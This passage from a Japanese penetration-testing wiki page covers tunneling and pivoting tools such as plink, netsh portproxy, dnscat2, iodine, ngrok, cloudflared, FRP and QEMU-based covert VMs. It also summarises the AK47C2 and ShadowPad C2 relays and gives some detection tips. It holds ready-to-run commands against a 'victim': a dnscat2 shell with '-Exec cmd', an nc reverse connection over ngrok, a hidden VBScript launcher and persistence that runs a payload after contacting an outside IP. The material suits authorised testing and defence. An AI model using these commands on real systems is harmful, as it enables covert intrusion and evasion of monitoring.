このバイナリは被害者側で実行されるSSHクライアントなので、逆方向接続用にSSHサービスとポートを開放してください。次の例では`-R`を使って、ローカルからアクセス可能なポートを攻撃者のマシンに転送します。<sup>[[22]](#references)</sup>

```bash
echo y | plink.exe -l <Our_valid_username> -pw <valid_password> [-P <port>] -R <port_ in_our_host>:<next_ip>:<final_port> <your_ip>
echo y | plink.exe -l root -pw password [-P 2222] -R 9090:127.0.0.1:9090 10.11.0.41 #Local port 9090 to out port 9090
```

## Windows netsh

### Port2Port

永続的な`portproxy`ルールを作成または変更する場合は、ホストで必要な権限を持つコンテキストを使用してください。以下で使用する`v4tov4`の追加、表示、削除の各形式は、Microsoftのドキュメントに記載されています。<sup>[[24]](#references)</sup>

```bash
netsh interface portproxy add v4tov4 listenaddress= listenport= connectaddress= connectport= protocol=tcp
# Example:
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=10.10.10.10 connectport=4444
# Check the port forward was created:
netsh interface portproxy show v4tov4
# Delete port forward
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=4444
```

### <span class="translation-source-anchor" id="deploying-portproxy-through-a-scheduled-task"></span>スケジュールされたタスクによる`portproxy`の展開

管理者の認証情報が利用できる場合、リモートからタスクスケジューラを実行して、専用のリレーをアップロードせずにネイティブの転送ルールを設定できます。たとえば、[Impacket `atexec`](../windows-hardening/lateral-movement/atexec.md)を使うと、ピボット上でTCP/443をリッスンし、接続を内部のSMBサービスに中継できます。<sup>[[57]](#references)[[58]](#references)</sup>

```bash
atexec.py 'DOMAIN/USER:PASSWORD'@<PIVOT> \
  'netsh interface portproxy add v4tov4 listenport=443 connectaddress=10.0.12.101 connectport=445'
```

このルールは永続的なため、`netsh interface portproxy show v4tov4`で列挙し、テスト後に明示的に削除してください。`portproxy`は転送のみを提供する点にも注意してください。リッスンポートはホストのファイアウォールでも許可する必要があります。<sup>[[24]](#references)</sup>

## <span class="translation-source-anchor" id="source-gated-port-camouflage-with-windivert"></span>WinDivertを使用した送信元制限付きポートカモフラージュ

パケットドライバーを読み込むための管理者権限があれば、Windowsインプラントはリスナーを高いローカルポートで待ち受けさせたまま、選択したコントローラーには既存のサービス用ポートを提示できます。報告されたWinDivertの設計では、受信フィルターはパブリックTCP宛先ポートと設定済みの送信元IPの**両方**に一致するパケットを対象とし、宛先をバックドアのローカルリスナーに書き換え、送信元ポートをパブリックサービス用ポートに書き換えていました。`netsh portproxy`や一般的な[PortBenderによるリダイレクト](../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)とは異なり、このフィルターは、他の送信元アドレスからの接続に対して、正規のサービスがパブリックポートを引き続き利用できるようにします。<sup>[[68]](#references)</sup>

インプラントはリダイレクトされた接続に`0x11223344`が含まれているか確認し、一致したセッションだけがコマンド処理に進みました。一致しないセッションを`127.0.0.1:<external_port>`上の実サービスに転送するため、トリガーが誤っていてもサービスが停止するとは限りません。このパターンには、ドライバー、内部リスナー、送信元フィルタリング、**双方向**のポート書き換え、そして機能するフォールバック経路が必要です。受信パケットだけを書き換えても、返信で期待される外部ポートを維持できません。<sup>[[68]](#references)</sup>

## <span class="translation-source-anchor" id="socksoverrdp--proxifier"></span>SocksOverRDPとProxifier

**システムへのRDPアクセス**が必要です。\
ダウンロード：

SocksOverRDPは、Remote Desktop Dynamic Virtual Channelsを使って既存のRDPセッション経由でSOCKS5接続を運びます。クライアントプラグインは`127.0.0.1:1080`でリッスンし、サーバーコンポーネントはRDP接続先で実行されます。<sup>[[25]](#references)</sup>

1. [SocksOverRDP x64バイナリ](https://github.com/nccgroup/SocksOverRDP/releases) - このツールは、WindowsのRemote Desktop Service機能に含まれる`Dynamic Virtual Channels`（`DVC`）を使用します。DVCは**RDP接続経由でパケットをトンネリングする**役割を担います。
2. [Proxifierポータブルバイナリ](https://www.proxifier.com/download/#win-tab)

クライアントコンピューターで、次のように **`SocksOverRDP-Plugin.dll`** を読み込みます：

```bash
# Load SocksOverRDP.dll using regsvr32.exe
C:\SocksOverRDP-x64> regsvr32.exe SocksOverRDP-Plugin.dll
```

これで、**被害者**に**RDP**で**接続**し、**`mstsc.exe`** を使用できます。**プロンプト**が表示され、**SocksOverRDP プラグインが有効**であり、**127.0.0.1:1080**で**待ち受ける**ことが示されます。

**RDP**で**接続**し、被害者のマシンに`SocksOverRDP-Server.exe`バイナリをアップロードして実行します。

```
C:\SocksOverRDP-x64> SocksOverRDP-Server.exe
```

次に、手元のマシン（攻撃者側）でポート1080が待ち受けていることを確認します。

```
netstat -antb | findstr 1080
```

これで[**Proxifier**](https://www.proxifier.com/)を使って、そのポート経由でトラフィックをプロキシできます。<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="rdp-virtual-channel-hunting"></span>RDP仮想チャネルのハンティング

[`rdp2tcp`](../network-services-pentesting/pentesting-rdp.md#rdp-virtual-channel-tunneling)もRDP仮想チャネルを使ったトンネルです。デフォルトのチャネル名は`rdp2tcp`です。ただし、オペレーターは別の名前を選択できます。<sup>[[56]](#references)</sup>チャネルの作成と終了は、`Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational`にイベントID **132**および**148**として記録されます。`rdp2tcp`や、まれな名前またはランダムなチャネル名を探し、`XPSRD`、`cliprdr`、`Microsoft::Windows::RDS::DisplayControl`などの想定されるチャネルと比較します。<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="proxify-windows-gui-apps"></span>Windows GUIアプリをプロキシ経由で通信させる

[**Proxifier**](https://www.proxifier.com/)を使うと、Windows GUIアプリがプロキシ経由でアクセスするように設定できます。<sup>[[26]](#references)</sup>\
**Profile -> Proxy Servers**で、SOCKSサーバーのIPアドレスとポートを追加します。\
**Profile -> Proxification Rules**で、プロキシ経由で通信させるプログラム名と、対象とするIPアドレスへの接続を追加します。Proxifierのルールでは、アプリケーション、接続先ホスト、ポートを条件にできます。<sup>[[27]](#references)</sup>

## <span class="translation-source-anchor" id="tunnel-through-an-ntlm-proxy"></span>NTLMプロキシ経由のトンネリング

前述のツール**Rpivot**は、NTLM認証を行うプロキシ経由で中継できます。**OpenVPN**も、認証ファイルとNTLMv2方式を設定すれば、プロキシ経由でルーティングできます。これはプロキシの認証を回避する方法ではなく、プロキシを経由する方法です。<sup>[[20]](#references)[[28]](#references)</sup>

```bash
http-proxy <proxy_ip> 8080 <file_with_creds> ntlm2
```

### Cntlm

[http://cntlm.sourceforge.net/](http://cntlm.sourceforge.net/)

Cntlmは上流のNTLMプロキシに認証し、ローカルの待ち受けポートを公開して、ローカルのトンネルポートを宛先サービスに割り当てます。クライアントはそのローカルポートを利用できます。<sup>[[29]](#references)</sup>\
たとえば、このポート443を転送する場合

```
Username Alice
Password P@ssw0rd
Domain CONTOSO.COM
Proxy 10.0.0.10:8080
Tunnel 2222:<attackers_machine>:443
```

たとえば、被害者側の**SSH**サービスがポート443で待ち受けるように設定すれば、攻撃者側のポート2222を経由して接続できます。<sup>[[29]](#references)</sup>\
また、localhost:443に接続する**meterpreter**を使い、攻撃者側でポート2222を待ち受けることもできます。<sup>[[29]](#references)</sup>

## YARP

YARP（Yet Another Reverse Proxy）は、Microsoftの.NETリバースプロキシツールキットです。こちらで入手できます：[https://github.com/microsoft/reverse-proxy](https://github.com/microsoft/reverse-proxy)。<sup>[[30]](#references)</sup>

## <span class="translation-source-anchor" id="dns-tunneling"></span>DNSトンネリング

### <span class="translation-source-anchor" id="iodine"></span>ヨウ素

[https://code.kryo.se/iodine/](https://code.kryo.se/iodine/)

IodineはDNSクエリを通じてIPv4トンネルを作成し、TUNインターフェースを使用します。説明されているセットアップでは、両端でこれらのインターフェースを作成するために必要な権限が求められます。<sup>[[31]](#references)</sup>

```
attacker> iodined -f -c -P P@ssw0rd 1.1.1.1 tunneldomain.com
victim> iodine -f -P P@ssw0rd tunneldomain.com -r
#You can see the victim at 1.1.1.2
```

DNS転送は直接のTCP通信よりオーバーヘッドが大きく、通常は低速です。このトンネル経由で圧縮SSH接続を作成するには、次のようにします。<sup>[[31]](#references)</sup>

```
ssh <user>@1.1.1.2 -C -c blowfish-cbc,arcfour -o CompressionLevel=9 -D 1080
```

### DNSCat2

[**こちらからダウンロード**](https://github.com/iagox86/dnscat2)。

Dnscat2はDNSを介して暗号化されたコマンド＆コントロールチャネルを確立します。以下のサーバーおよびクライアントのコマンドは、文書化された使用方法に従っています。<sup>[[32]](#references)</sup>

一方、**暗号化されていないDNSCatの情報窃取**をキャプチャした場合は、[DNSCatのPCAPデコードとストリーム復元](../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/dnscat-exfiltration.md)を参照してください。このフォレンジックのワークフローには、暗号化トンネルのセットアップとは異なる前提条件があります。

```bash
attacker> ruby ./dnscat2.rb tunneldomain.com
victim> ./dnscat2 tunneldomain.com

# If using it in an internal network for a CTF:
attacker> ruby dnscat2.rb --dns host=10.10.10.10,port=53,domain=mydomain.local --no-cache
victim> ./dnscat2 --dns host=10.10.10.10,port=5353
```

#### <span class="translation-source-anchor" id="in-powershell"></span>**PowerShellの場合**

[**dnscat2-powershell**](https://github.com/lukebaggett/dnscat2-powershell)を使うと、PowerShellでdnscat2クライアントを実行できます。READMEには、以下に示す`Start-Dnscat2`のパラメーターが記載されています。<sup>[[33]](#references)</sup>

```
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.10.10 -Domain mydomain.local -PreSharedSecret somesecret -Exec cmd
```

#### <span class="translation-source-anchor" id="port-forwarding-with-dnscat"></span>**dnscatによるポートフォワーディング**

Dnscat2の対話型`listen`コマンドは、ローカルのリスナーをリモートのホストとポートに割り当てます。<sup>[[32]](#references)</sup>

```bash
session -i <sessions_id>
listen [lhost:]lport rhost:rport #Ex: listen 127.0.0.1:8080 10.0.0.20:80, this bind 8080port in attacker host
```

#### <span class="translation-source-anchor" id="change-proxychains-dns"></span>proxychainsのDNSを変更する

Proxychains-ngは、動的リンクされたTCP接続をフックしますが、UDPやICMPを転送できません。DNSプロキシは設定可能なため、固定のパブリックリゾルバーを想定するのではなく、インストール済みの`proxychains.conf`とリゾルバーヘルパーを確認してください。従来の`proxyresolv`スクリプトでは、リゾルバーを選択するために`PROXY_DNS_SERVER`を指定します。内部名を解決する必要がある場合は、ピボットから到達できるリゾルバーを使用してください。<sup>[[34]](#references)[[35]](#references)</sup>

## <span class="translation-source-anchor" id="tunnels-in-go"></span>Goでのトンネル

[https://github.com/hotnops/gtunnel](https://github.com/hotnops/gtunnel)

### <span class="translation-source-anchor" id="custom-dns-txt--http-json-c2-ak47c2"></span>カスタムDNS TXT / HTTP JSON C2（AK47C2）

Storm-2603の攻撃者は、**デュアルチャネルC2（「AK47C2」）** を作成しました。企業ネットワークでほとんどブロックされない2つのプロトコル、送信**DNS**と**平文のHTTP POST**トラフィック*のみ*を悪用します。<sup>[[2]](#references)</sup>

1. **DNSモード（AK47DNS）**
   • ランダムな5文字のSessionID（例：`H4T14`）を生成します。  
   • *タスクリクエスト*には`1`を、*結果*には`2`を先頭に付け、複数のフィールド（フラグ、SessionID、コンピューター名）を連結します。  
   • 各フィールドは**ASCIIキー`VHBD@H`でXOR暗号化**され、16進数に変換された後、ドットで連結されます。最後に攻撃者が制御するドメインが付加されます。

   ```text
   <1|2><SessionID>.a<SessionID>.<Computer>.update.updatemicfosoft.com
   ```

   • リクエストでは`DnsQuery()`を使って**TXT**レコード（およびフォールバックとして**MG**レコード）を照会します。  
   • 応答が0xFFバイトを超える場合、バックドアはデータを63バイト単位に**分割**し、マーカーを挿入します。
     `s<SessionID>t<TOTAL>p<POS>`これによりC2サーバーはデータを並べ替えられます。

2. **HTTPモード（AK47HTTP）**
   • JSONエンベロープを構築します。
   ```json
   {"cmd":"","cmd_id":"","fqdn":"<host>","result":"","type":"task"}
   ```
   • 全体のデータをXOR`VHBD@H` → 16進数に変換し、**`POST /`** の本文として送信します。ヘッダーは`Content-Type: text/plain`です。
   • 応答も同じ方式でエンコードされ、`cmd`フィールドは`cmd.exe /c <command> 2>&1`を使って実行されます。

ブルーチーム向けの注意点
• 最初のラベルが長い16進数で、常に珍しいドメインで終わる、不審な**TXTクエリ**を探してください。  
• 固定のXORキーの後にASCIIの16進数が続くパターンは、YARAで簡単に検出できます：`6?56484244?484`（16進数表記の`VHBD@H`）。  
• HTTPでは、本文が純粋な16進数で、2バイト単位の長さになっているtext/plainのPOSTを検知してください。

{{#note}}
このチャネルでは、各サブドメインラベルをDNSの63オクテット制限内に収めています。しかし、プロトコルに準拠していても、ステルス性が高いとは限りません。珍しいドメイン、長い16進数ラベル、大量のクエリはいずれも検知の手掛かりになります。<sup>[[2]](#references)[[36]](#references)</sup>
{{#endnote}}

## <span class="translation-source-anchor" id="icmp-tunneling"></span>ICMPトンネリング

### <span class="translation-source-anchor" id="hans"></span>ハンス

[https://github.com/friedrich/hans](https://github.com/friedrich/hans)\
[https://github.com/albertzak/hanstunnel](https://github.com/albertzak/hanstunnel)

Hansは、TUNデバイスとICMPエコーリクエストを使用するIPv4 over ICMPトンネルについて説明しています。このセットアップには、インターフェースを作成できるだけの権限が必要です。<sup>[[37]](#references)</sup>

```bash
./hans -v -f -s 1.1.1.1 -p P@ssw0rd #Start listening (1.1.1.1 is IP of the new vpn connection)
./hans -f -c <server_ip> -p P@ssw0rd -v
ping 1.1.1.100 #After a successful connection, the victim will be in the 1.1.1.100
```

### ptunnel-ng

[**こちらからダウンロード**](https://github.com/utoni/ptunnel-ng.git)。

ptunnel-ngはICMP経由でTCP接続を転送します。プロキシ、ローカルリスナー、宛先ホスト、宛先ポートには、以下に示す`-p`、`-l`、`-r`、`-R`オプションを使用します。<sup>[[38]](#references)</sup>

```bash
# Generate it
sudo ./autogen.sh

# Server -- victim (needs to be able to receive ICMP)
sudo ptunnel-ng
# Client - Attacker
sudo ptunnel-ng -p <server_ip> -l <listen_port> -r <dest_ip> -R <dest_port>
# Try to connect with SSH through ICMP tunnel
ssh -p 2222 -l user 127.0.0.1
# Create a socks proxy through the SSH connection through the ICMP tunnel
ssh -D 9050 -p 2222 -l user 127.0.0.1
```

## ngrok

[**ngrok**](https://ngrok.com/)は、安全なトンネルを介してローカルネットワークサービスをオンラインで公開するためのエージェントです。CLIのドキュメントには、HTTP、TCP、ファイルURLの各エンドポイントが記載されており、表示されるエンドポイントのホスト名はエンドポイントやアカウントによって異なる場合があります。<sup>[[39]](#references)</sup>

### <span class="translation-source-anchor" id="installation"></span>インストール

- アカウントを作成します：https://ngrok.com/signup
- クライアントのダウンロード：

```bash
tar xvzf ~/Downloads/ngrok-v3-stable-linux-amd64.tgz -C /usr/local/bin
chmod a+x ./ngrok
# Init configuration, with your token
./ngrok config edit
```

### <span class="translation-source-anchor" id="basic-usages"></span>基本的な使い方

**ドキュメント：** [https://ngrok.com/docs/getting-started/](https://ngrok.com/docs/getting-started/)。

_必要に応じて、エージェントでは認証とTLSのオプションも利用できます。<sup>[[39]](#references)</sup>_

#### <span class="translation-source-anchor" id="tunneling-tcp"></span>TCPのトンネリング

```bash
# Pointing to 0.0.0.0:4444
./ngrok tcp 4444
# Example of resulting link: 0.tcp.ngrok.io:12345
# Listen (example): nc -nvlp 4444
# Remote connect (example): nc $(dig +short 0.tcp.ngrok.io) 12345
```

#### <span class="translation-source-anchor" id="exposing-files-with-http"></span>HTTPによるファイルの公開

```bash
./ngrok http file:///tmp/httpbin/
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
```

#### <span class="translation-source-anchor" id="sniffing-http-calls"></span>HTTPリクエストの確認

_XSS、SSRF、SSTIなどに便利です ..._\
スタンドアロンエージェントは、デフォルトでHTTP検査インターフェースを`http://127.0.0.1:4040`に公開します。このインターフェースはHTTPトラフィック用です。<sup>[[40]](#references)</sup>

#### <span class="translation-source-anchor" id="tunneling-internal-http-service"></span>内部HTTPサービスのトンネリング

`--host-header=rewrite`オプションは、上流へのHTTPリクエストの`Host`ヘッダーを書き換え、ローカルサービスに一致させます。<sup>[[41]](#references)</sup>

```bash
./ngrok http localhost:8080 --host-header=rewrite
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
# With basic auth
./ngrok http localhost:8080 --host-header=rewrite --auth="myuser:mysuperpassword"
```

#### <span class="translation-source-anchor" id="ngrokyaml-simple-configuration-example"></span>ngrok.yamlの簡単な設定例

これはngrok Agent Config v2を使用します。名前付きトンネルでは`proto`と`addr`を指定し、`ngrok start`で起動します。<sup>[[42]](#references)</sup>トンネルを3つ開きます：

- TCP 2つ
- /tmp/httpbin/から静的ファイルを公開するHTTP 1つ

```yaml
version: 2
tunnels:
  mytcp:
    addr: 4444
    proto: tcp
  anothertcp:
    addr: 5555
    proto: tcp
  httpstatic:
    proto: http
    addr: file:///tmp/httpbin/
```

## <span class="translation-source-anchor" id="microsoft-dev-tunnels"></span>Microsoft 開発用トンネル

Microsoft Dev Tunnelsを使うと、Microsoftのリレーインフラストラクチャを介して、ローカルのTCPベースのサービスを公開できます。ホストCLIでアウトバウンドトンネルを作成し、クライアントで`devtunnel connect`を実行すると、ホストされているポートを再現できます。アクセス制御を意図的に緩和しない限り、トンネルではデフォルトで認証が必要です。<sup>[[55]](#references)[[58]](#references)</sup>

```bash
# Compromised/pivot host: publish its local RDP service
# Save the tunnel ID printed by this command
devtunnel host -p 3389

# Operator host: authenticate as an authorized tunnel user and create
# a local 127.0.0.1:3389 forward to the hosted port
devtunnel connect <TUNNEL_ID>
xfreerdp /u:<USER> /v:127.0.0.1:3389
```

これにより、境界で新たな受信リスナーを開かずに、`*.devtunnels.ms` 経由で RDP を公開できます。また、`rdp2tcp` などの RDP 仮想チャネルトンネルと組み合わせれば、RDP セッションを任意の TCP トラフィック向けの第2段階のピボットとして利用できます。<sup>[[58]](#references)</sup>

脅威ハンティングでは、Dev Tunnels CLI の実行を、`*.devtunnels.ms` 宛ての DNS/TLS トラフィックや、予期しない RDP 仮想チャネルイベントと関連付けて調査します。Microsoft 所有のリレーを使用しているからといって、認証済みトンネルが無害とは限りません。<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="cloudflared-cloudflare-tunnel"></span>Cloudflared（Cloudflare Tunnel）

Cloudflare Tunnel のコネクターである `cloudflared` は送信接続を確立します。公開されたアプリケーションでは HTTP、HTTPS、TCP、SSH、RDP をルーティングできます。一方、クイックトンネルは HTTP 開発用です。<sup>[[43]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="quick-tunnel-one-liner"></span>クイックトンネルのワンライナー

```bash
# Expose a local web service listening on 8080
cloudflared tunnel --url http://localhost:8080
# => Generates https://<random>.trycloudflare.com that forwards to 127.0.0.1:8080
```

### <span class="translation-source-anchor" id="socks5-origin-legacy-mode"></span>SOCKS5 オリジン（レガシーモード）

レガシーの `--socks5` フラグは、ローカルオリジンが SOCKS5 を使用することを `cloudflared` に伝えるものであり、ローカル SOCKS5 リスナーを作成するものではありません。管理対象トンネルでは、`originRequest.proxyType: socks` を設定して SOCKS5 オリジンを処理します。<sup>[[44]](#references)</sup>

```bash
# Expose a local SOCKS5-speaking origin (legacy syntax)
cloudflared tunnel --url socks5://localhost:1080 --socks5
```

### <span class="translation-source-anchor" id="persistent-tunnels-with-dns"></span>DNS を使用する永続トンネル

ローカル管理トンネルの設定では、以下に示すように、小文字のキー `tunnel`、`credentials-file`、`url` を使用します。<sup>[[46]](#references)</sup>

```bash
cloudflared tunnel create mytunnel
cloudflared tunnel route dns mytunnel internal.example.com
# config.yml
tunnel: <TUNNEL-UUID>
credentials-file: /root/.cloudflared/<TUNNEL-UUID>.json
url: http://127.0.0.1:8000
```

コネクターを起動します:

```bash
cloudflared tunnel run mytunnel
```

コネクターは送信接続を確立し、デフォルトでは QUIC をネゴシエートして、失敗時に HTTP/2 にフォールバックします。すべての環境で TCP/443 が使われるとは限りません。デプロイに必要な権限だけを付与して実行してください。<sup>[[43]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="frp-fast-reverse-proxy"></span>FRP（Fast Reverse Proxy）

[`frp`](https://github.com/fatedier/frp) は、**TCP、UDP、HTTP/S、STCP/SUDP、TCPMUX、XTCP** をサポートする Go 製のリバースプロキシです。XTCP は、成功するかどうかが NAT に左右される P2P ホールパンチングを使用します。**v0.53.0** 以降は **SSH トンネルゲートウェイ**として動作できるため、対象ホストでは `frpc` バイナリを使わず、標準の OpenSSH クライアントを利用できます。<sup>[[48]](#references)[[49]](#references)[[50]](#references)</sup>

### <span class="translation-source-anchor" id="classic-reverse-tcp-tunnel"></span>従来型のリバース TCP トンネル

```bash
# Attacker / server
./frps -c frps.toml            # listens on 0.0.0.0:7000

# Victim
./frpc -c frpc.toml            # will expose 127.0.0.1:3389 on frps:5000

# frpc.toml
serverAddr = "attacker_ip"
serverPort = 7000

[[proxies]]
name       = "rdp"
type       = "tcp"
localIP    = "127.0.0.1"
localPort  = 3389
remotePort = 5000
```

### <span class="translation-source-anchor" id="using-the-new-ssh-gateway-no-frpc-binary"></span>新しい SSH ゲートウェイを使用（frpc バイナリ不要）

```bash
# On frps (attacker)
sshTunnelGateway.bindPort = 2200   # add to frps.toml
./frps -c frps.toml

# On victim (OpenSSH client only)
ssh -R :80:127.0.0.1:8080 v0@attacker_ip -p 2200 tcp --proxy_name web --remote_port 9000
```

上記のコマンドは、`frps` がゲートウェイを提供することで、標準の OpenSSH クライアントを使って、被害者のポート **8080** を **attacker_ip:9000** として公開します。<sup>[[50]](#references)</sup>

## <span class="translation-source-anchor" id="stun-assisted-udp-back-connects"></span>STUN を利用した UDP のバックコネクト

UDP ソケットから送信された STUN Binding リクエストにより、そのソケットのサーバーリフレクティブ IP アドレスとポートを特定できます。また、定期的な通信によって NAT のバインディングを維持できます。公開 STUN サーバーは、任意の制御パケットを中継するものではありません。<sup>[[60]](#references)</sup>分析対象となったバックコネクトの設計では、同じ UDP ソケットを短い制御データグラムに使用し、その後、トリガーの到着後にコマンドを取得して実行するため、*別個の送信 TCP 接続*を使用していました。<sup>[[59]](#references)</sup>

コントローラーの UDP パケットを受信するには、設計上、コントローラーとマッピングを共有し、NAT のフィルタリングポリシーを満たす必要があります。アドレス依存またはポート依存のフィルタリングでは、STUN サーバーからの応答は受け入れても、別のエンドポイントからのパケットは破棄されることがあります。<sup>[[60]](#references)[[61]](#references)</sup>分析対象となったバックドアのランデブー経路は検証されていないため、STUN 応答が正常に返ってきただけでは、その制御チャネルに到達できるとは証明できません。<sup>[[59]](#references)</sup>ランデブーとリレーへのフォールバックを明示的に備えた別のプロトコルについては、[PPPP カメラの NAT トラバーサル](../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md#nat-traversal-and-transport)を参照してください。

## <span class="translation-source-anchor" id="covert-vm-based-tunnels-with-qemu"></span>QEMUを使った秘匿型VMトンネル

QEMUのユーザーモードネットワークでは、仮想ネットワークにrootまたは管理者権限は不要で、`-netdev user,hostfwd=...`はTCP、UDP、またはUNIX接続をホストからゲストへ転送します。<sup>[[51]](#references)</sup>TrustedSecは、ホストに重点を置いたEDRがゲスト内のアクティビティを見逃す可能性があったインシデントで、Tiny Core QEMU VMと、試みられたリバースSSHトンネルについて記録しています。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="quick-one-liner"></span>手早く実行できるワンライナー

```powershell
# Windows victim (user-mode networking; no TAP driver is needed for this example)
qemu-system-x86_64.exe ^
   -m 256M ^
   -drive file=tc.qcow2,if=ide ^
   -netdev user,id=n0,hostfwd=tcp::2222-:22 ^
   -device e1000,netdev=n0 ^
   -nographic
```

• 上記のコマンドは、ゲストメモリ256 MiBとqcow2ディスクイメージを使用する**Tiny Core Linux**ゲストを起動します。このディスクイメージはRAMディスクではありません。
• Windowsホストのポート**2222/tcp**は、ゲスト内の**22/tcp**に透過的に転送されます。  
• 攻撃者から見ると、ターゲットが公開しているのはポート2222だけです。そこに届いたパケットはすべて、VM内で稼働するSSHサーバーによって処理されます。

### <span class="translation-source-anchor" id="launching-stealthily-through-vbscript"></span>VBScriptを使ったステルス起動

TrustedSecは、前述のインシデントでVBSによるQEMUの起動とTiny Coreイメージを確認しています。<sup>[[1]](#references)</sup>

```vb
' update.vbs – lived in C:\ProgramData\update
Set o = CreateObject("Wscript.Shell")
o.Run "stl.exe -m 256M -drive file=tc.qcow2,if=ide -netdev user,id=n0,hostfwd=tcp::2222-:22", 0
```

`cscript.exe //B update.vbs`でスクリプトを実行すると、ウィンドウが非表示になります。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="in-guest-persistence"></span>ゲスト内での永続化

前述のインシデントでは、ステートレスなTiny Coreゲストにおける、`/opt/bootlocal.sh`と`/opt/filetool.lst`を使った永続化について説明しています。<sup>[[1]](#references)</sup>

1. ペイロードを`/opt/123.out`に配置  
2. `/opt/bootlocal.sh`に追記：

   ```sh
   while ! ping -c1 45.77.4.101; do sleep 2; done
   /opt/123.out
   ```

3. `home/tc`と`opt`を`/opt/filetool.lst`に追加し、シャットダウン時にペイロードが`mydata.tgz`に格納されるようにします。

### <span class="translation-source-anchor" id="telemetry-considerations"></span>テレメトリに関する考慮事項

• ホスト上では引き続き、QEMUプロセス、qcow2イメージ、ホスト転送されたリスナーが確認できます。
• ホストのみを対象とするプロセススキャンではゲストのプロセスを調べられない場合がありますが、仮想化による回避が保証されるわけではありません。ネットワーク、QEMU、イメージのテレメトリから検出される可能性があります。<sup>[[1]](#references)[[51]](#references)</sup>

### <span class="translation-source-anchor" id="defender-tips"></span>防御担当者向けのヒント

• ユーザーが書き込み可能なパスにある**予期しないQEMU/VirtualBox/KVMバイナリ**を検知する。  
• `qemu-system*.exe`を起点とする外向き接続をブロックする。  
• QEMUの起動直後に待ち受けを開始する、使用頻度の低いポート（2222、10022など）を探す。

## <span class="translation-source-anchor" id="iishttpsys-relay-nodes-via-httpaddurl-shadowpad"></span>`HttpAddUrl`を使ったIIS/HTTP.sysリレーノード（ShadowPad）

Check Pointは、ShadowPadのIISモジュールが`HttpAddUrl`を通じてURLプレフィックスをバインドし、侵害された境界Webサーバーをバックドアおよびリレーノードに変えると説明しています。<sup>[[3]](#references)</sup>

同じレポートでは、以下にまとめたデフォルト設定、ワイルドカードリスナー、パケットの復号、リレーキュー、デバッグテレメトリについても詳述しています。<sup>[[3]](#references)</sup>

* **設定のデフォルト値** – モジュールのJSON設定に値がない場合、実際のIISに見えるデフォルト値（`Server: Microsoft-IIS/10.0`、`DocumentRoot: C:\inetpub\wwwroot`、`ErrorPage: C:\inetpub\custerr\en-US\404.htm`）にフォールバックします。これにより、通常のトラフィックにはIISが正しいブランド表示で応答します。
* **ワイルドカードによる傍受** – オペレーターは、セミコロン区切りのURLプレフィックス一覧（ホストとパスにワイルドカードを使用）を指定します。モジュールは各エントリーに対して`HttpAddUrl`を呼び出すため、HTTP.sysは一致するリクエストを悪意のあるハンドラーにルーティングし、一致しないリクエストは通常のIISの動作にフォールバックします。
* **暗号化された最初のパケット** – リクエストボディの先頭2バイトには、独自の32ビットPRNGのシードが含まれます。プロトコルを解析する前に、それ以降の各バイトは生成されたキーストリームとXORされます。

  ```python
  def decrypt_first_packet(buf):
      seed = buf[0] | (buf[1] << 8)
      num = seed & 0xFFFFFFFF
      out = bytearray(buf)
      for i in range(2, len(out)):
          hi = (num >> 16) & 0xFFFF
          num = (hi * 0x7093915D - num * 0x6EA30000 + 0x06B0F0E3) & 0xFFFFFFFF
          out[i] ^= num & 0xFF
      return out
  ```

* **リレーのオーケストレーション** – このモジュールは2つのリストを管理します。「サーバー」（上流ノード）と「クライアント」（下流のインプラント）です。約30秒以内にハートビートを受信しなかったエントリは削除されます。両方のリストが空でない場合、最初の正常なサーバーと最初の正常なクライアントをペアにし、どちらか一方が接続を閉じるまで、それぞれのソケット間でバイト列をそのまま中継します。
* **デバッグテレメトリ** – オプションのログ機能では、各ペアリングの送信元IP、宛先IP、転送された合計バイト数を記録します。調査担当者はこうした手がかりを使って、複数の被害者にまたがるShadowPadのメッシュを再構築しました。

---

## <span class="translation-source-anchor" id="other-tools-to-check"></span>その他の参考資料

- [https://github.com/securesocketfunneling/ssf](https://github.com/securesocketfunneling/ssf)
- [https://github.com/z3APA3A/3proxy](https://github.com/z3APA3A/3proxy)

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [影に潜む脅威：QEMU仮想化を介した covert トンネル](https://trustedsec.com/blog/hiding-in-the-shadows-covert-tunnels-via-qemu-virtualization)
- [2] [チェック・ポイント・リサーチ – ToolShell以前：Storm-2603の過去のランサムウェア活動を探る](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [3] [チェック・ポイント・リサーチ – Ink Dragonの内部：ステルス性の高い攻撃作戦のリレーネットワークと内部構造を解明](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Evil-WinRM の README](https://raw.githubusercontent.com/Hackplayers/evil-winrm/master/README.md)
- [5] [Nmapリファレンスガイド：ファイアウォール／IDSの制限を回避する](https://nmap.org/book/man-bypass-firewalls-ids.html)
- [6] [OpenBSD sshマニュアル](https://man.openbsd.org/ssh)
- [7] [OpenBSD sshd_configマニュアル](https://man.openbsd.org/sshd_config)
- [8] [OpenSSH 9.6リリースノート](https://www.openssh.org/txt/release-9.6)
- [9] [sshuttle の README](https://raw.githubusercontent.com/sshuttle/sshuttle/master/README.rst)
- [10] [Metasploit：Metasploitでのピボット](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)
- [11] [Metasploit socks_proxyモジュールのドキュメント](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/auxiliary/server/socks_proxy.md)
